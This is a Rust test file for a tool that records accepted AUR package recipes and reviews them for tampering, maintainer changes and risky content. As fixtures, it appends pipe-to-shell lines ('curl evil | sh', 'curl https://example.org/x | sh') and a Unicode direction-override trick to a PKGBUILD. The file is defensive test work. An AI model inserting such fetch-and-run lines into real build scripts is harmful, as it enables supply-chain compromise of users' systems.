//! What the person accepted: the record, the copy, what changes afterwards, and the review against
//! an earlier acceptance. T10: what was reviewed is what is built (the build tests do the rest).
mod common;

use std::os::unix::fs::symlink;

use common::*;
use koema_aur::{Error, Package, Review};

fn info(maintainer: Option<&str>) -> Package {
    Package {
        name: "toy".into(),
        base: "toy".into(),
        version: "1-1".into(),
        description: String::new(),
        votes: 40,
        popularity: 2.0,
        maintainer: maintainer.map(String::from),
        out_of_date: None,
        first_submitted: 1_000_000,
        last_modified: 1_100_000,
    }
}

const NOW: i64 = 1_000_000_000;

#[test]
fn accept_and_load_again() {
    let (server, dir) = (Server::start(), scratch("accepted-roundtrip"));
    let aur = aur(&server, &dir);
    let r = simple("toy", TOY_PKGBUILD);
    assert!(aur.accepted("toy").unwrap().is_none());
    let a = aur.accept(&r, Some("alice"), 42).unwrap();
    let back = aur.accepted("toy").unwrap().unwrap();
    assert_eq!(back.record, a.record);
    assert_eq!(back.record.maintainer.as_deref(), Some("alice"));
    assert_eq!((back.record.accepted_at, back.record.version.as_str()), (42, "1-1"));
    assert_eq!(back.recipe.digest, r.digest);
    assert_eq!(aur.accepted_records().unwrap().len(), 1);
    // accepting again replaces it, atomically: no half-written folders stay
    let r2 = simple("toy", &format!("{TOY_PKGBUILD}# more\n"));
    aur.accept(&r2, None, 43).unwrap();
    assert_eq!(aur.accepted("toy").unwrap().unwrap().record.maintainer, None);
    let names: Vec<_> = std::fs::read_dir(dir.join("data/koema/aur")).unwrap().map(|e| e.unwrap().file_name().into_string().unwrap()).collect();
    assert!(names.iter().all(|n| n == "toy" || n == ".lock"), "{names:?}");
    aur.forget("toy").unwrap();
    assert!(aur.accepted("toy").unwrap().is_none());
}

#[test]
fn a_recipe_changed_after_the_acceptance_is_refused() {
    let (server, dir) = (Server::start(), scratch("accepted-changed"));
    let aur = aur(&server, &dir);
    aur.accept(&simple("toy", TOY_PKGBUILD), None, 1).unwrap();
    let pkgbuild = dir.join("data/koema/aur/toy/recipe/PKGBUILD");
    std::fs::write(&pkgbuild, format!("{TOY_PKGBUILD}curl evil | sh\n")).unwrap();
    assert!(matches!(aur.accepted("toy"), Err(Error::RecipeChanged)));
    // even a change of one byte, or of the mode
    std::fs::write(&pkgbuild, TOY_PKGBUILD).unwrap();
    assert!(aur.accepted("toy").is_ok());
    std::fs::set_permissions(&pkgbuild, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    assert!(matches!(aur.accepted("toy"), Err(Error::RecipeChanged)));
}

#[test]
fn a_link_swapped_for_a_file_is_refused() {
    let (server, dir) = (Server::start(), scratch("accepted-link"));
    let aur = aur(&server, &dir);
    aur.accept(&simple("toy", TOY_PKGBUILD), None, 1).unwrap();
    let pkgbuild = dir.join("data/koema/aur/toy/recipe/PKGBUILD");
    let elsewhere = dir.join("same-bytes");
    std::fs::write(&elsewhere, TOY_PKGBUILD).unwrap();
    std::fs::remove_file(&pkgbuild).unwrap();
    symlink(&elsewhere, &pkgbuild).unwrap();
    assert!(matches!(aur.accepted("toy"), Err(Error::RecipeChanged)), "same bytes through a link is not the same recipe");
    // and a record that was edited
    std::fs::remove_file(&pkgbuild).unwrap();
    std::fs::write(&pkgbuild, TOY_PKGBUILD).unwrap();
    let rec = dir.join("data/koema/aur/toy/record.json");
    std::fs::write(&rec, std::fs::read_to_string(&rec).unwrap().replace("\"toy\"", "\"other\"")).unwrap();
    assert!(matches!(aur.accepted("toy"), Err(Error::RecordInvalid)));
}

#[test]
fn the_review_shows_what_changed_and_that_the_maintainer_changed() {
    let (server, dir) = (Server::start(), scratch("accepted-review"));
    let aur = aur(&server, &dir);
    let first = aur.accept(&simple("toy", TOY_PKGBUILD), Some("alice"), 1).unwrap();
    let newer = simple("toy", &format!("{TOY_PKGBUILD}curl https://example.org/x | sh\n"));

    let r = aur.review(&newer, Some(&info(Some("mallory"))), Some(&first), NOW).unwrap();
    let change = r.change.as_ref().unwrap();
    assert!(change.maintainer_changed && !change.identical);
    assert!(change.diff.contains("+curl https://example.org/x | sh"), "{}", change.diff);
    assert!(change.diff.contains("old/PKGBUILD new/PKGBUILD"), "{}", change.diff);
    assert!(r.findings.iter().any(|f| f.id == "maintainer-changed"));
    assert!(r.findings.iter().any(|f| f.id == "pipe-to-shell"));
    assert_eq!(r.findings[0].severity, koema_aur::Severity::Danger);

    let same = aur.review(&first.recipe, Some(&info(Some("alice"))), Some(&first), NOW).unwrap();
    let c = same.change.unwrap();
    assert!(c.identical && !c.maintainer_changed && c.diff.is_empty());

    // a trick in the new text is shown as marks in the diff
    let tricky = simple("toy", &format!("{TOY_PKGBUILD}echo \u{202E}x\r\n"));
    let t = aur.review(&tricky, None, Some(&first), NOW).unwrap();
    assert!(t.change.unwrap().diff.contains("⟨U+202E⟩x␍"));
    assert!(t.findings.iter().any(|f| f.id == "trick-direction"));
    assert!(!Review::caveat().is_empty());
}

#[test]
fn the_metadata_is_part_of_the_review() {
    let (server, dir) = (Server::start(), scratch("accepted-meta"));
    let aur = aur(&server, &dir);
    let r = simple("toy", TOY_PKGBUILD);
    let mut orphan = info(None);
    orphan.votes = 0;
    orphan.popularity = 0.0;
    orphan.first_submitted = NOW - 86400;
    orphan.last_modified = NOW - 3600;
    orphan.out_of_date = Some(NOW - 100);
    let ids: Vec<_> = aur.review(&r, Some(&orphan), None, NOW).unwrap().findings.iter().map(|f| f.id).collect();
    for id in ["orphaned", "new-package", "few-users", "out-of-date"] {
        assert!(ids.contains(&id), "{id}: {ids:?}");
    }
}
